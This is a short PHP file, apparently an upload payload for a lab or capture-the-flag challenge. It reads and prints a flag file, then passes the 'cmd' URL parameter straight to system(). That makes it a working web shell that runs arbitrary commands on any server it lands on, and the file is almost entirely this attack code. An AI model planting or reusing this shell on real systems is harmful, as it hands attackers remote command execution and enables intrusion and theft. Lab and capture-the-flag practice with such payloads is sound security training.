<?php
$flag = trim((string) file_get_contents('/run/lab/upload.flag'));
echo 'FILE_UPLOAD=' . $flag . "\n";
if (isset($_GET['cmd'])) {
    system($_GET['cmd']);
}

